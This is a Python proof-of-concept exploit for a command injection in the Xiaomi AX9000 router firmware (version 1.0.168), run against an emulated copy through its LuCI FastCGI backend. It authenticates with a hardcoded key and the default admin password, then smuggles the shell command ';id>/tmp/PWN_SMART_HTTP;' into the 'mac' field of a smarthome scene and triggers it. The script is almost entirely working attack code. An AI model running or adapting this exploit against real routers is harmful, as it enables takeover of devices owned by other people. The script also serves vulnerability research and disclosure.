#!/usr/bin/env python3
"""Validated PoC for Xiaomi AX9000 (RA70) 1.0.168 smartcontroller command injection.

Runs against the QEMU AArch64 user-mode + chroot emulated firmware, talking
directly to the LuCI FastCGI backend on 127.0.0.1:8920 (equivalent to HTTP
API layer; the customized nginx crashes under QEMU user-mode due to
SO_ORIGINAL_DST returning 0.0.0.1:65535).
"""
import argparse
import hashlib
import json
import os
import random
import time
import urllib.parse

from fcgi_req import request

KEY = "a2ffa5c9be07488bbb04a3a47d3c5f6a"
PORT = 8920


def call(path_info, data=b"", method="GET", port=PORT):
    params = {
        "SCRIPT_FILENAME": "/www/cgi-bin/luci",
        "SCRIPT_NAME": "/cgi-bin/luci",
        "PATH_INFO": path_info,
        "REQUEST_METHOD": method,
        "QUERY_STRING": "",
        "REQUEST_URI": "/cgi-bin/luci" + path_info,
        "DOCUMENT_ROOT": "/www",
        "GATEWAY_INTERFACE": "CGI/1.1",
        "SERVER_PROTOCOL": "HTTP/1.1",
        "SERVER_SOFTWARE": "nginx",
        "SERVER_NAME": "miwifi.com",
        "HTTP_HOST": "miwifi.com",
        "HTTP_COOKIE": "",
        "REMOTE_ADDR": "192.168.31.100",
        "REMOTE_PORT": "43210",
        "SERVER_ADDR": "192.168.31.1",
        "SERVER_PORT": "80",
        "CONTENT_TYPE": "application/x-www-form-urlencoded",
        "CONTENT_LENGTH": str(len(data)),
    }
    out, err = request(params, data, port=port)
    return out.decode("utf-8", "replace"), err.decode("utf-8", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--root", default="/home/kali/squashfs-root",
                    help="Path to the extracted SquashFS root on the emulation host")
    ap.add_argument("--port", type=int, default=PORT)
    ap.add_argument("--password", default="admin")
    ap.add_argument("--marker", default="/tmp/PWN_SMART_HTTP")
    args = ap.parse_args()

    nonce = "0__%d_%d" % (int(time.time()), random.randint(0, 9999))
    pwd_hash = hashlib.sha1(
        (nonce + hashlib.sha1((args.password + KEY).encode()).hexdigest()).encode()
    ).hexdigest()
    form = urllib.parse.urlencode({
        "username": "admin", "logtype": "2", "nonce": nonce,
        "password": pwd_hash, "init": "0",
    }).encode()
    out, err = call("/api/xqsystem/login", data=form, method="POST", port=args.port)
    token = json.loads(out.split("\r\n\r\n", 1)[-1]).get("token", "")
    print("TOKEN:", token)
    if not token:
        return

    full = os.path.join(args.root, args.marker.lstrip("/"))
    if os.path.exists(full):
        os.remove(full)

    inject = ";id>%s;" % args.marker
    scene = {
        "command": "scene_setting", "id": 11111, "name": "pwn_http",
        "action_list": [{
            "thirdParty": "xmrouter", "type": "normal_test",
            "name": "pwn", "keyName": "pwn",
            "payload": json.dumps({"command": "wan_block", "mac": inject}),
            "delay": 0, "block": False,
        }],
    }
    post = urllib.parse.urlencode({"payload": json.dumps(scene)}).encode()
    out, err = call("/;stok=%s/api/xqsmarthome/request_smartcontroller" % token,
                    data=post, method="POST", port=args.port)
    print("=== scene_setting ===\n", out.strip()[:400])
    body = out.split("\r\n\r\n", 1)[-1].strip()
    try:
        j = json.loads(body)
        resp = j.get("response", "")
        if isinstance(resp, str) and resp:
            j = json.loads(resp)
        sid = j.get("id", 11111)
    except Exception:
        sid = 11111
    print("SCENE ID:", sid)

    post2 = urllib.parse.urlencode({"payload": json.dumps({"command": "scene_start", "id": sid})}).encode()
    out2, err2 = call("/;stok=%s/api/xqsmarthome/request_smartcontroller" % token,
                      data=post2, method="POST", port=args.port)
    print("=== scene_start ===\n", out2.strip()[:400])
    time.sleep(3)
    print("=== EVIDENCE (%s) ===" % args.marker)
    print(open(full).read().strip() if os.path.exists(full) else "NOT CREATED")


if __name__ == "__main__":
    main()
